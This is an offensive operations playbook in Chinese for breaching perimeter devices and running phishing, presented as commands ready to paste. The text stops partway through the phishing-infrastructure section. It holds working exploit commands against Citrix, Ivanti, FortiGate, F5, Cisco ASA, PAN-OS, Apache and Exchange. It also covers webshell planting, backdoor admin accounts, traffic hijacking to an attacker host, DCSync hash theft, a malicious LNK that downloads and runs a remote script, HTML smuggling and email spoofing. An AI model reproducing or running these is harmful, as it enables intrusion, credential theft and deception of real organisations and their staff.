# EDGE-AND-SOCIAL — 边界设备突破 + 社工投递作战卡

**本卡定位**：解「外网第一个 shell 从哪来」的两条主线——软件/硬件边界设备（ADC、SSL-VPN、防火墙、负载均衡、邮件网关）的直接突破，与经人投递（邮件附件、钓鱼反代、短信语音、物理近场）。
每个条目固定四段式：**指纹 → 影响版本 → 利用命令 → 判据**，命令可原样粘进终端改 `[T]`。
约定：`[T]`=目标域名或 IP、`[PORT]`=服务端口、`[ATT]`=攻击机 IP、`[DOM]`=域 FQDN（`corp.local`）、`[USER]`/`[PASS]`=已控凭据、`[LHOST]`=回连地址。默认在 Linux 攻击机执行，标 `[设备]` 的在设备本地 shell 执行。拿到 shell 之后的动作跳 `credential-lateral/`、`persistence/`、`c2-covert/` 三张卡。

---

## 一、边界设备（指纹 + 版本 + 利用 + 判据）

### 1.1 Citrix ADC / Gateway — CVE-2023-4966（CitrixBleed）与 CVE-2019-19781

**指纹**

```bash
curl -skI "https://[T]/vpn/index.html" | grep -Ei 'NSC_AAAC|NSC_TASS|Citrix'
curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' "https://[T]/"
# 200 且 Location 含 /vpn/tmindex.html 或 /Citrix/StoreWeb/ → Citrix 门户
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/nitro/v1/config/nsversion"   # 401 = NetScaler 管理面活着
nmap -p443 --script ssl-cert [T] | grep -iE 'citrix|netscaler'
```

**影响版本**

- CitrixBleed：NetScaler ADC / Gateway 13.1 < 13.1-49.15、13.0 < 13.0-92.19、14.1 < 14.1-8.50，12.1 全系（EOL）、12.0 全系（EOL）。
- CVE-2019-19781：10.5、11.1、12.0、12.1、13.0 全系（未打 2019-12 之后补丁的镜像）。

**利用一：CitrixBleed 内存泄露（未认证读 session cookie）**

```bash
# Host 头塞 24576 字节触发越界读，响应体尾部带进程内存（含 NSC_AAAC / NSC_TASS）
python3 - <<'PY'
import socket, ssl
T, P = "[T]", 443
req = (b"GET /oauth/idp/.well-known/openid-configuration HTTP/1.1\r\n"
       b"Host: " + b"a" * 24576 + b"\r\nConnection: close\r\n\r\n")
c = ssl._create_unverified_context().wrap_socket(socket.create_connection((T, P)), server_hostname=T)
c.sendall(req)
out = b""
while True:
    d = c.recv(65535)
    if not d: break
    out += d
open("leak.bin", "wb").write(out)
print("bytes", len(out))
PY
strings -a leak.bin | grep -Eo 'NSC_[A-Z]+=[A-Za-z0-9+/=]{16,}' | sort -u
# 8k / 12k / 16k / 24k 四档 Host 长度各打一次，取回包最大的那一档
```

**利用二：拿到 cookie 后的认证态跳板**

```bash
curl -sk "https://[T]/oauth/idp/userinfo" -H 'Cookie: NSC_AAAC=[LEAKED]' | head -c 400
# 200 + JSON 含 "sub"/"email" → 会话有效，等价管理员登录
curl -sk "https://[T]/nitro/v1/config/systemuser" -H 'Cookie: NSC_AAAC=[LEAKED]' | head -c 400
# 读本地账号表 → 后续用 CVE-2023-3519（未认证 RCE）或直接改配置落点
```

**利用三：CVE-2019-19781 路径穿越 + Perl 模板注入**

```bash
# 探穿越：读设备配置
curl -sk "https://[T]/vpn/../vpns/cfg/smb.conf" | head -c 200
# 写模板：newbm.pl 落一个含 [% %] 的 portal XML
curl -sk "https://[T]/vpn/../vpns/portal/scripts/newbm.pl" \
  --data-urlencode 'url=http://x' \
  --data-urlencode 'title=pwn' \
  --data-urlencode 'desc=[% template.new({"BLOCK" => "print `id`"}) %]'
# 触发渲染
curl -sk "https://[T]/vpns/portal/pwn.xml"
```

**判据**

- `leak.bin` 中出现 `NSC_AAAC=` 或 `NSC_TASS=` 的完整 base64 串 → CitrixBleed 成立。
- `/oauth/idp/userinfo` 返回 200 + JSON → 泄露的会话可用。
- `pwn.xml` 响应含 `uid=0(root)` / `gid=0` → 模板注入执行成功。
- `/vpn/../vpns/cfg/smb.conf` 返回含 `[global]` → 穿越成立。
- 修复后基线：13.1-49.15 及以上对超长 Host 返回 400 且不回显内存。

### 1.2 Ivanti / Pulse Connect Secure — CVE-2023-46805 + CVE-2024-21887

**指纹**

```bash
curl -sk "https://[T]/dana-na/auth/url_default/welcome.cgi" | grep -Eoi 'Pulse Secure|Ivanti|build [0-9.]+' | sort -u
curl -skI "https://[T]/dana-na/auth/url_default/welcome.cgi" | grep -i 'set-cookie'   # DSID=...
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/dana/html5acc/guacamole/"     # 200/302 = 存在
```

**影响版本**：ICS 9.1R18.x < 9.1R18.4、22.7R2.x < 22.7R2.4；Connect Secure 22.7R1.x < 22.7R1.1；Pulse Secure 9.1R17 及更早全系。

**利用一：认证绕过（路径前缀欺骗）**

```bash
curl -sk "https://[T]/api/v1/totp/user-backup-code/../../system/system-information" | head -c 500
```

认证中间件只匹配 `/api/v1/totp` 前缀，`../..` 归一化后落到 `/system/system-information`，免认证返回设备信息。

**利用二：命令注入（keys-status 分号拼接）**

```bash
curl -sk -X POST "https://[T]/api/v1/totp/user-backup-code/../../license/keys-status/;id;" | head -c 400
# URL 编码版，部分前端会对明文分号做拦截
curl -sk -X POST "https://[T]/api/v1/totp/user-backup-code/../../license/keys-status/%3Bid%3B" | head -c 400
```

**利用三：落 shell 与取证清点**

```bash
curl -sk -X POST "https://[T]/api/v1/totp/user-backup-code/../../license/keys-status/;echo%20Y21rZGlyPi90bXAvZDtjaG1vZCAreCAvdG1wL2Q7L3RtcC9k%20|base64%20-d|sh;" | head -c 200
# 带外确认
curl -sk -X POST "https://[T]/api/v1/totp/user-backup-code/../../license/keys-status/;curl%20[ATT]/p%3Fh%3D%24(hostname);" 
curl -sk -X POST "https://[T]/api/v1/totp/user-backup-code/../../license/keys-status/;ls%20-la%20/home/runtime/tmp/tt/;" | head -c 600
```

**判据**

- `system-information` 在无 cookie 时返回 200 + `<system-information>` XML → 46805 成立。
- `keys-status/;id;` 返回体含 `uid=0(root) gid=0(root)` → 21887 成立。
- `/home/runtime/tmp/tt/silverpearl.pm` 时间戳与其它 .pm 不一致 → 已被前人改过。
- 已修复基线：9.1R18.4 / 22.7R2.4 对 `../..` 返回 400 且 `keys-status` 拒绝分号。

### 1.3 Fortinet FortiGate — CVE-2022-42475 与 CVE-2018-13379

**指纹**

```bash
curl -sk "https://[T]/remote/login?lang=en" | grep -Eoi 'FortiGate|FORTINET|/sslvpn/' | sort -u
curl -skI "https://[T]/remote/login" | grep -i 'set-cookie'          # SVPNCOOKIE=
curl -sk "https://[T]/remote/info" | head -c 300                      # XML 带版本
nmap -p10443 --script ssl-cert [T] | grep -i forti
```

**影响版本**

- CVE-2018-13379：FortiOS 5.4.6-5.4.12、5.6.3-5.6.7、6.0.0-6.0.4（SSL-VPN 门户开启）。
- CVE-2022-42475：FortiOS 7.2.0-7.2.2、7.0.0-7.0.8、6.4.0-6.4.11、6.2.0-6.2.12、6.0.x；FortiProxy 7.2.0-7.2.1、7.0.0-7.0.6、2.0.x；FortiADC 部分版本。

**利用一：CVE-2018-13379 读 sslvpn_websession（明文凭据）**

```bash
curl -sk "https://[T]/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession" -o web.session
head -c 200 web.session
strings -a web.session | grep -Ei 'username|password|var fgt_lang' | head -20
# 变体：多绕一层，避开 WAF 对 ../ 的规则
curl -sk "https://[T]/remote/fgt_lang?lang=/..%2f..%2f..%2f..%2f..%2fdev/cmdb/sslvpn_websession" -o web2.session
```

**利用二：CVE-2022-42475（sslvpnd 堆溢出，未认证 RCE）**

```bash
# 公开 PoC（HTTP/2 前置的 sslvpnd 溢出，打 10443/443 均可）
python3 cve-2022-42475.py -t "https://[T]:10443" -c 'id'
# 溢出成功标志：sslvpnd 重启，随后用落点 webshell 验证
curl -sk "https://[T]/[WEBSHELL]?cmd=id" | head -c 200
```

**利用三：配置外带与持久化落点核查**

```bash
# 设备本地（需已 shell）
show full-configuration | grep -Ei 'set password|set private-key|community'
show system admin
show vpn ssl settings
ls -l /data/etc/ld.so.preload /data/lib/libips.so /data/lib/libips.bak
```

**判据**

- `web.session` 以 `var fgt_lang` 开头且含 `username=` / `password=` 明文对 → 13379 成立，直接拿 VPN 账号。
- `cve-2022-42475.py` 返回命令回显含 `uid=` → 42475 成立。
- `/data/etc/ld.so.preload` 存在且指向 `/data/lib/libips.so`、同名 `.bak` 同时存在 → 设备已被植 rootkit（真实攻击的落点组合）。
- 修复基线：7.2.3 / 7.0.9 / 6.4.12 起 sslvpnd 无越界；13379 修补后 `fgt_lang` 对 `../` 返回 400。

### 1.4 F5 BIG-IP — CVE-2023-46747 与 CVE-2022-1388

**指纹**

```bash
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/mgmt/shared/identified-devices/config/device-info"   # 401 = iControl REST 活着
curl -sk "https://[T]/mgmt/tm/sys/version" | head -c 200                                                     # 401 JSON = 版本接口
curl -skI "https://[T]/tmui/login.jsp" | grep -Ei 'BIGIPAuthCookie|BIGIPAuthUsernameCookie'
curl -sk "https://[T]/tmui/login.jsp" | grep -Eoi 'BIG-IP[^<]{0,20}|F5 Networks' | sort -u
```

**影响版本**

- CVE-2022-1388：16.1.x < 16.1.2.2、15.1.x < 15.1.5.1、14.1.x < 14.1.4.1、13.1.x < 13.1.3.6、12.1.x < 12.1.5.3、11.6.x < 11.6.5.3。
- CVE-2023-46747：17.1.0 < 17.1.0.3、16.1.0 < 16.1.3.1、15.1.0 < 15.1.8.1、14.1.0 < 14.1.4.6、13.1.0 < 13.1.5.1。

**利用一：CVE-2022-1388 头部走私绕认证**

```bash
curl -sk -X POST "https://[T]/mgmt/tm/util/bash" \
  -H "X-F5-Auth-Token: a" \
  -H "Connection: X-F5-Auth-Token" \
  -H "Content-Type: application/json" \
  -d '{"command":"run","utilCmdArgs":"-c id"}'
```

**利用二：CVE-2023-46747 AJP 走私（未认证 → bash 执行）**

```bash
# 公开 PoC：AJP 前置 + Transfer-Encoding/Content-Length 双头，body 夹一条发往 127.0.0.1:8100 的 /mgmt/tm/util/bash
python3 CVE-2023-46747.py -u "https://[T]" -c "id"
# 落本地管理员（改配置面，比每次打洞稳）
python3 CVE-2023-46747.py -u "https://[T]" -c "tmsh create auth user [USER] partition-access all password [PASS] shell bash"
```

**判据**

- 返回 JSON 含 `"kind":"tm:util:bash:runstate"` 且 `commandResult` 里有 `uid=0(root) gid=0` → RCE 成立。
- `/mgmt/tm/auth/user` 能列出新增账号 → 落地持久化成功。
- 修复基线：46747 修补后 AJP 前置请求返回 400 且 body 里的二次请求被丢弃。

### 1.5 Cisco ASA — CVE-2020-3187 路径穿越

**指纹**

```bash
curl -skI "https://[T]/+CSCOE+/logon.html" | grep -Ei 'Server: Cisco|webvpn='
curl -sk "https://[T]/+CSCOE+/logon.html" | grep -Eoi 'Cisco ASDM|WebVPN' | sort -u
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/CSCOSSLC/tunnel"
```

**影响版本**：ASA 9.6 < 9.6.4.40、9.7 < 9.7.1.17、9.8 < 9.8.4.25、9.9 < 9.9.2.55、9.10 < 9.10.1.40、9.12 < 9.12.3.7、9.13 < 9.13.1.10、9.14 < 9.14.1.10；FTD 6.2.3 < 6.2.3.16、6.3.0 < 6.3.0.6、6.4.0 < 6.4.0.9、6.5.0 < 6.5.0.5。

**利用：穿越读 + 穿越删（任意文件删除是官方定性）**

```bash
# 读：穿越到 htdocs 下的静态文件
curl -sk "https://[T]/+CSCOE+/session_password.html/../../../../asa/htdocs/logon.html" | head -c 200
# 删：对已存在文件发一次，再用正常路径回读确认 404
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/+CSCOE+/blank.html"
curl -sk -X POST "https://[T]/+CSCOE+/session_password.html/../../../../asa/htdocs/blank.html"
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/+CSCOE+/blank.html"
```

**判据**

- 遍历读返回 200 且含 `<!DOCTYPE HTML` / HTML 片段 → 穿越成立。
- 删除前后同一路径 200 → 404 → 任意文件删除成立（真打时选 `asa/htdocs/logon.html` 之类造成登录页白屏，运维可观测但恢复需重刷镜像）。
- 修复基线：9.12.4 / 9.14.2 起该路径返回 400。

### 1.6 PAN-OS — CVE-2024-3400 GlobalProtect 命令注入

**指纹**

```bash
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/global-protect/login.esp"   # 200 = GlobalProtect 门户
curl -sk "https://[T]/global-protect/login.esp" | grep -Eoi 'PAN-[0-9.]+|GlobalProtect' | sort -u
curl -sk -o /dev/null -w '%{http_code}\n' "https://[T]/ssl-vpn/hipreport.esp"       # 500/400 = 端点存在
curl -skI "https://[T]/global-protect/portal/css/login.css" | head -5
```

**影响版本**：PAN-OS 10.2 < 10.2.9-h1、11.0 < 11.0.4-h1、11.1 < 11.1.2-h3（GlobalProtect 网关或门户已启用）。

**利用：SESSID cookie 注入（命令输出写到 webroot 再回读）**

```bash
# 注入点：SESSID 值未过滤直接进 shell 的文件写入路径
curl -sk "https://[T]/ssl-vpn/hipreport.esp" \
  -H 'Cookie: SESSID=/../../../var/appweb/sslvpndocs/global-protect/portal/images/out.txt;id>/var/appweb/sslvpndocs/global-protect/portal/images/out.txt;' \
  -d 'x' -o /dev/null -w '%{http_code}\n'
# 回读
curl -sk "https://[T]/global-protect/portal/images/out.txt"
# 落 webshell（PHP 解析位）
curl -sk "https://[T]/ssl-vpn/hipreport.esp" \
  -H 'Cookie: SESSID=/../../../var/appweb/sslvpndocs/global-protect/portal/images/s.php;echo%20PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+%20|base64%20-d>/var/appweb/sslvpndocs/global-protect/portal/images/s.php;' -d 'x'
curl -sk "https://[T]/global-protect/portal/images/s.php?c=id"
```

**判据**

- `out.txt` 返回 `uid=0(root) gid=0(root)` → 命令注入成立（root 是 GlobalProtect 进程身份）。
- `s.php?c=id` 有回显 → 落点可执行，拿到稳定 shell。
- `/var/appweb/sslvpndocs/global-protect/portal/images/` 下出现非 `*.png/*.ico` 文件 → 已被打过。
- 修复基线：10.2.9-h1 / 11.0.4-h1 / 11.1.2-h3 起 SESSID 做白名单校验，注入串返回 400。

### 1.7 负载均衡 / 反代 — ACL 绕过与路径穿越

**HAProxy ACL 绕过**（规则写作 `use_backend adm if { path_beg /admin }`）

```bash
# 逐条试：大小写 / 双斜杠 / 点段 / 编码 / 绝对 URI / 参数分隔
for p in "/admin/x" "/adMin/x" "//admin/x" "/./admin/x" "/%2fadmin/x" "/admin%2fx" "/public/../admin/x" "/admin/x;/" "/admin/x%00"; do
  printf '%s ' "$(curl -sk -o /dev/null -w '%{http_code}' "https://[T]$p")"; echo "$p"
done
curl -sk -o /dev/null -w '%{http_code}\n' --request-target "http://[T]/admin/x" "https://[T]/"
# Host 类 ACL：hdr(host) -i admin.internal 的四条绕过
for h in "admin.internal" "admin.internal." "admin.internal:443" "admin.internal%00.example.com"; do
  printf '%s ' "$(curl -sk -o /dev/null -w '%{http_code}' -H "Host: $h" "https://[T]/"); echo "$h"
done
```

**Nginx alias 穿越**（`location /img { alias /var/www/img/; }` 缺尾斜杠，或多层 alias）

```bash
curl --path-as-is "https://[T]/img../etc/passwd"
curl --path-as-is "https://[T]/img..%2f..%2fetc%2fpasswd"
curl --path-as-is "https://[T]/img%2e%2e/etc/passwd"
curl --path-as-is "https://[T]/static../app/config.py"
curl --path-as-is "https://[T]/img..;/..;/etc/passwd"
```

**Apache 路径规范化**（CVE-2021-41773 / CVE-2021-42013，2.4.49 与 2.4.50）

```bash
curl --path-as-is "http://[T]/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
curl --path-as-is "http://[T]/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
# 2.4.49 且 mod_cgi 开启 → 直接 RCE
curl --path-as-is -X POST "http://[T]/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh" \
  --data 'echo Content-Type: text/plain; echo; id'
```

**判据**

- 同一资源 `/admin/x` 返回 403，任一变形返回 200/302 → ACL 绕过成立，后端路由表直接对攻击者可见。
- 穿越返回 `root:x:0:0:root:/root:/bin/bash` → 读成立；`uid=48(apache)` → cgi 执行成立，可接着弹 shell。
- 修复基线：HAProxy 2.6+ 用 `path` 精确匹配 + `http-request deny` 前置；Nginx alias 一律补尾斜杠；Apache 升 2.4.51。

### 1.8 边界设备后渗透 — 配置里的凭据、本地账号、SNMP、持久化

**配置面落点**

```bash
# Citrix
cat /nsconfig/ns.conf | grep -Ei 'set system user|encrypted|add ssl certkey'
ls -l /nsconfig/ssl/ /flash/nsconfig/
# FortiGate（CLI）
show full-configuration | grep -Ei 'set password|set private-key|set community'
# F5
grep -REi 'password|secret|community' /config/bigip.conf /config/bigip/auth/user.conf
ls -l /config/ssl/private/
# PAN-OS
show config running | match 'password|secret|community'
ls -l /opt/pancfg/mgmt/saved-configs/
# ASA
show running-config | include 'username|enable password|snmp-server community|pre-shared-key'
```

**本地账号落地**

```bash
# Citrix（NetScaler shell）
add system user svc-backup P@ssw0rd!2026 -externalAuth DISABLED
bind system user svc-backup superuser 100
# FortiGate
config system admin
    edit svc-backup
        set password ENC [HASH]
        set trusthost1 0.0.0.0 0.0.0.0
        set accprofile super_admin
    next
end
# F5
tmsh create auth user svc-backup partition-access all password [PASS] shell bash
# PAN-OS
set mgt-config users svc-backup password [PASS]
set mgt-config users svc-backup permissions role-based superuser yes
```

**SNMP 与只读信息面**

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt [T]
snmpwalk -v2c -c public [T] 1.3.6.1.2.1.1
snmpwalk -v2c -c public [T] 1.3.6.1.4.1.12356.101.1          # Fortinet MIB
snmpwalk -v2c -c public [T] 1.3.6.1.4.1.5951.1               # NetScaler MIB
snmpwalk -v2c -c public [T] 1.3.6.1.4.1.3375.2.1             # F5 MIB
```

**持久化：改账号 + 改路由 + 改 DNS（把内网流量引到自建节点）**

```bash
# Citrix
add route 10.20.0.0 255.255.0.0 [ATT]
set dns nameServer [ATT]
# FortiGate
config router static
    edit 0
        set dst 10.20.0.0 255.255.0.0
        set gateway [ATT]
    next
end
config system dns
    set primary [ATT]
end
# F5
tmsh create net route rt-hijack network 10.20.0.0/16 gw [ATT]
# PAN-OS
set network virtual-router default routing-table ip static-route hijack destination 10.20.0.0/16 nexthop ip-address [ATT]
```

**判据**

- `show system admin` / `tmsh list auth user` 里出现自己新建的账号且 `trusthost` 为全网 → 持久化落地。
- 设备路由表出现指向 `[ATT]` 的条目，且内网段流量在 `[ATT]` 的 `tcpdump -ni any port 443` 里可见 → 流量劫持生效。
- `snmpwalk 1.3.6.1.2.1.1.5` 拿到设备名、`1.3.6.1.4.1.*` 拿到型号 → 指纹补齐，供后续横向选型。

---

## 二、Exchange 与邮件边界

### 2.9 Exchange 探测矩阵

```bash
for p in /autodiscover/autodiscover.xml /EWS/Exchange.asmx /owa/ /ecp/ /mapi/ /powershell /rpc/rpcproxy.dll /oab/ /Microsoft-Server-ActiveSync; do
  printf '%s %s\n' "$(curl -sk -o /dev/null -w '%{http_code}' "https://[T]$p")" "$p"
done
# 版本头（X-OWA-Version 直接映射 CU 与补丁级别）
curl -skI "https://[T]/owa/" | grep -Ei 'x-owa-version|x-feserver|x-diaginfo|x-beserver|x-aspnet-version'
# Autodiscover 探活（带合法 XML 体）
curl -sk -X POST "https://[T]/autodiscover/autodiscover.xml" \
  -H 'Content-Type: text/xml' \
  --data '<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006"><Request><EMailAddress>a@[DOM]</EMailAddress><AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a</AcceptableResponseSchema></Request></Autodiscover>' | head -c 400
# 认证类型
curl -skI "https://[T]/EWS/Exchange.asmx" | grep -i 'www-authenticate'
```

**判据**：`401 + WWW-Authenticate: Negotiate|NTLM` = 活的 Exchange；`X-OWA-Version: 15.1.2507.x` 直接在补丁表里查对应 CVE（15.1.2507.6 在 ProxyShell 影响区间内）；`/mapi/emsmdb` 返回 401 而 `/owa/` 返回 302 = 邮箱服务在线，反代链路完整。

### 2.10 ProxyLogon（CVE-2021-26855）判据 + ProxyShell（34473/34523/31207）三洞链

**ProxyLogon 判据请求（SSRF 到本地 ECP）**

```bash
curl -sk -i "https://[T]/ecp/default.flt" \
  -H 'Cookie: X-AnonResource=true; X-AnonResource-Backend=localhost/ecp/default.flt?~3; X-BEResource=localhost/ecp/default.flt?~3;' | head -20
```

判据：返回 500 且 body 含 `NegotiateSecurityContext` 或 `X-BEResource` 的报错 → 26855 命中，可继续 SSRF 拿 ECP 管理员票据并落 webshell（27065 任意文件写）。

**ProxyShell 三洞链**

```bash
# 洞1 认证前路径混淆：autodiscover 的 @x 前缀吃掉认证检查
curl -sk -o /dev/null -w '%{http_code} -> %{redirect_url}\n' \
  "https://[T]/autodiscover/autodiscover.json?@x/owa/&Email=autodiscover/autodiscover.json%3f@x"
# 302 到 /owa/ = CVE-2021-34473 成立
# 洞2 拿到 LegacyDN（后续 /powershell 的 X-Rps-CAT 需要）
curl -sk -X POST "https://[T]/autodiscover/autodiscover.json?@x/mapi/emsmdb/?&Email=autodiscover/autodiscover.json%3f@x" \
  -H 'Content-Type: text/xml' --data @autodiscover.xml | head -c 600
# 洞3 任意文件写：把 .aspx 写到 wwwroot（需 34523 + 31207 组合）
python3 proxyshell.py -u "https://[T]" -e "administrator@[DOM]" --write-aspx
```

手工发 `/powershell` 写文件的关键请求（`X-Rps-CAT` 为洞2 换来的 ECP 令牌）：

```http
POST /powershell HTTP/1.1
Host: [T]
Content-Type: application/soap+xml;charset=UTF-8
X-Rps-CAT: [TOKEN]

<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"><s:Body>
<NewMailboxExportRequest xmlns="http://schemas.microsoft.com/exchange/services/2006/messages">
 <Mailbox>administrator@[DOM]</Mailbox>
 <FilePath>\\127.0.0.1\c$\inetpub\wwwroot\aspnet_client\s.aspx</FilePath>
</NewMailboxExportRequest></s:Body></s:Envelope>
```

**判据**：`https://[T]/aspnet_client/s.aspx?c=id` 回显 `nt authority\system` → 全链成立，OAB/ECP 侧已等价域内高权（Exchange 机器账号在 AD 里带 WriteDacl）。

### 2.11 Exchange 后渗透 — Exchange Windows Permissions → WriteDacl → DCSync

```powershell
# 1) 确认当前身份与组归属（Exchange 机器账号或已控域号）
whoami /groups | findstr /i "Exchange"
net group "Exchange Windows Permissions" /domain
net group "Exchange Trusted Subsystem" /domain
# 2) 加人（已在 Exchange Trusted Subsystem 或 Exchange 服务器本地管理员即可）
Add-ADGroupMember -Identity "Exchange Windows Permissions" -Members svc-backup
# 3) 对该组授域对象 DCSync（PowerView）
. .\PowerView.ps1
$cred = Get-Credential
Add-DomainObjectAcl -TargetIdentity "DC=[DOM_DN]" -PrincipalIdentity svc-backup -Rights DCSync -Credential $cred
# 4) 验证 ACE
Get-DomainObjectAcl -Identity "DC=[DOM_DN]" -ResolveGUIDs | ? { $_.SecurityIdentifier -match 'S-1-5-21-.*-1[0-9]{3}$' }
```

```bash
# 5) 拉 hash（Linux 侧同义实现）
impacket-dacledit -action write -rights DCSync -principal svc-backup -target-dn "DC=corp,DC=local" "corp.local/[USER]:[PASS]@[DC]"
impacket-secretsdump -just-dc-user krbtgt "corp.local/svc-backup:[PASS]@[DC]"
impacket-secretsdump -just-dc "corp.local/svc-backup:[PASS]@[DC]" | tee dcsync.txt
```

**判据**：`dcsync.txt` 出现 `krbtgt:502:aad3b435b51404ee...` 与各用户 `:::hash:::` 行 → 域控完全失守，可做黄金票据。ACE 写入成功的判据是 `dacledit` 输出 `[+] ACL modified`，或 PowerView 里目标 ACE 的 `ActiveDirectoryRights` 含 `ExtendedRight (1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)`。

### 2.12 邮件网关绕过 — 五种附件构造要点

**LNK（双扩展名 + 系统图标）**

```powershell
$s = (New-Object -ComObject WScript.Shell).CreateShortcut("$env:TEMP\invoice_2026.pdf.lnk")
$s.TargetPath = "C:\Windows\System32\cmd.exe"
$s.Arguments = '/c powershell -w hidden -nop -ep bypass -c "iwr -UseB http://[ATT]/a.ps1 -OutFile $env:TEMP\a.ps1; & $env:TEMP\a.ps1"'
$s.IconLocation = "%SystemRoot%\system32\shell32.dll,70"
$s.WindowStyle = 7
$s.Save()
```

要点：`IconLocation` 用 Acrobat/Word 的 exe 图标；文件名用 `_` 补齐到 60 字符把 `.lnk` 挤出预览区；打包进 zip 时保留 `invoice.pdf.lnk` 原名。

**ISO（Windows 10/11 双击即挂载，MOTW 不继承）**

```bash
mkdir -p /tmp/iso && cp invoice_2026.pdf.lnk readme.txt /tmp/iso/
genisoimage -o invoice_2026.iso -J -R -V "INVOICE_2026" /tmp/iso/
# Windows 侧等价
# oscdimg -m -o -u2 -udfver102 -lINVOICE C:\iso C:\invoice_2026.iso
```

**IMG / VHD（同 ISO 思路，容量更小，部分网关只查 ISO 魔数）**

```bash
qemu-img create -f vpc -s 32M payload.vhd
# 挂载后写入 lnk，再卸载；Windows 侧用 diskpart create vdisk maximum=32
```

**OneNote（.one 内嵌对象 + 一句诱导文案）**

```text
新建 .one → 插入 → 文件 → 选 .hta/.bat 作为嵌入附件 → 页面上打「双击查看加密附件」
点击时 OneNote 弹确认框，点开由 wscript/mshta 执行，落点在 %TEMP%
命中条件：目标装了 OneNote 2016/2019 或 Win10 自带 OneNote
```

**HTML smuggling（浏览器侧生成落地文件，网关只看到 HTML）**

```html
<script>
const b64 = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAA..."; // 任意 payload 的 base64
const raw = atob(b64), buf = new Uint8Array(raw.length);
for (let i = 0; i < raw.length; i++) buf[i] = raw.charCodeAt(i);
const a = document.createElement('a');
a.href = URL.createObjectURL(new Blob([buf], {type: 'application/octet-stream'}));
a.download = 'invoice_2026.iso';
a.click();
</script>
```

要点：`Blob` 拼接避免出现可被静态扫描的 MZ 头；下载后引导「右键 → 打开」；配 Cloudflare Worker 前置，`Content-Type: text/html` 全程。

**判据**：网关放行后目标机出现 `Zone.Identifier` 缺失（ISO/VHD/OneNote 路径）→ 绕过成立；`%TEMP%` 出现 `a.ps1` 且 `Get-ChildItem $env:TEMP -Filter *.ps1 | Sort LastWriteTime -Desc` 最新一条是本轮时间 → 落地执行成立。

### 2.13 SPF / DKIM / DMARC 弱配置利用 + 显示名欺骗 + 同形字

```bash
dig +short TXT [DOM] | grep -i spf
dig +short TXT _dmarc.[DOM]
dig +short TXT default._domainkey.[DOM]
dig +short TXT selector1._domainkey.[DOM]
dig +short TXT selector1._domainkey.[DOM] | grep -o 'p=[A-Za-z0-9+/=]*' | head -c 40
# 子域策略与继承漏洞
dig +short TXT _dmarc.mail.[DOM]
```

弱配置判据：SPF 结尾 `~all` / `?all` / 无 `-all`；DMARC `p=none` 或无 `rua`；子域 `sp=none` 且主域 `p=reject`（打子域即可）；DKIM 选择器缺失或密钥 1024 位。

```bash
# 用自建 MTA 直投，SPF ~all 时信封域用目标域
swaks --to victim@[DOM] --from ceo@[DOM] \
  --h-From '"CEO Name" <ceo@[DOM]>' --h-Reply-To 'ceo@[DOM]' \
  --server [ATT] --port 25 --body "..." --header-X-Mailer 'Microsoft Exchange'
# 显示名欺骗（信封域是自己的，认证全过，收件人只看到显示名）
swaks --to victim@[DOM] --from it-helpdesk@[ATT_DOMAIN] \
  --h-From '"IT Helpdesk <it@[DOM]>" <it-helpdesk@[ATT_DOMAIN]>' \
  --server [ATT] --port 25 --body "..."
# 同形字注册清单
dnstwist --registered [DOM] > lookalike.txt
dnstwist --homoglyph --registered [DOM] >> lookalike.txt
dnstwist --tld [DOM] --format list >> lookalike.txt
```

要点：显示名里塞真实域名的写法在 Outlook 里显示为 `IT Helpdesk <it@corp.com>`（真实发件地址需展开邮件头才见）；同形字用西里尔 `а`(U+0430)/`е`(U+0435)/`о`(U+043E)，IDN 用 `xn--` 形式注册后配 EV 证书更好过浏览器告警横幅。

**判据**：`swaks` 回 `250 2.0.0 Ok: queued as ...` 且目标收件箱里邮件头 `Authentication-Results` 无 `dmarc=fail` → 直投成功；只有 `spf=fail` 但 DMARC 为 `p=none` 时邮件照样进收件箱。

---

## 三、钓鱼基础设施

### 3.14 域名选型 / 证书 / SMTP 中继 / 发信 IP 预热

```bash
# 域名选型：业务词组合、拼写变体、TLD 变体、连字符变体
dnstwist --registered [DOM] --format cli | head -40
whois [CANDIDATE_DOMAIN] | grep -Ei 'creation|registrar'
# 上架前查黑名单与历史信誉
curl -s "https://api.mailcheck.cc/v1/check?domain=[CANDIDATE_DOMAIN]"
dig +short MX [CANDIDATE_DOMAIN]
```

```bash
# 证书：DNS-01 拿泛域名，Cloudflare 托管解析（源站 IP 不外露）
certbot certonly --dns-cloudflare \
  --dns-cloudflare-credentials ~/.secrets/cf.ini \
  -d '[CANDIDATE_DOMAIN]' -d '*.[CANDIDATE_DOMAIN]' \
  --agree-tos -m ops@[CANDIDATE_DOMAIN] --non-interactive
# 自签场景（内网横向用）
openssl req -x509 -newkey rsa:4096 -nodes -days 365 \
  -keyout key.pem -out cert.pem -subj "/CN=[T]"
```

```bash
# 自建 postfix（控 IP、控日志、控速率）
postconf -e 'myhostname=mail.[CANDIDATE_DOMAIN]'
postconf -e 'mydomain=[CANDIDATE_DOMAIN]'
postconf -e 'smtpd_tls_security_level=may'
postconf -e 'smtpd_relay_restrictions=permit_mynetworks,permit_sasl_authenticated,reject'
postconf -e 'smtp_tls_security_level=dane'
postfix reload
# DKIM 签名键
opendkim-genkey -b 2048 -d [CANDIDATE_DOMAIN] -s mail -D /etc/opendkim/keys/
cat /etc/opendkim/keys/mail.txt     # 这条 TXT 要贴到 mail._domainkey
```

```bash
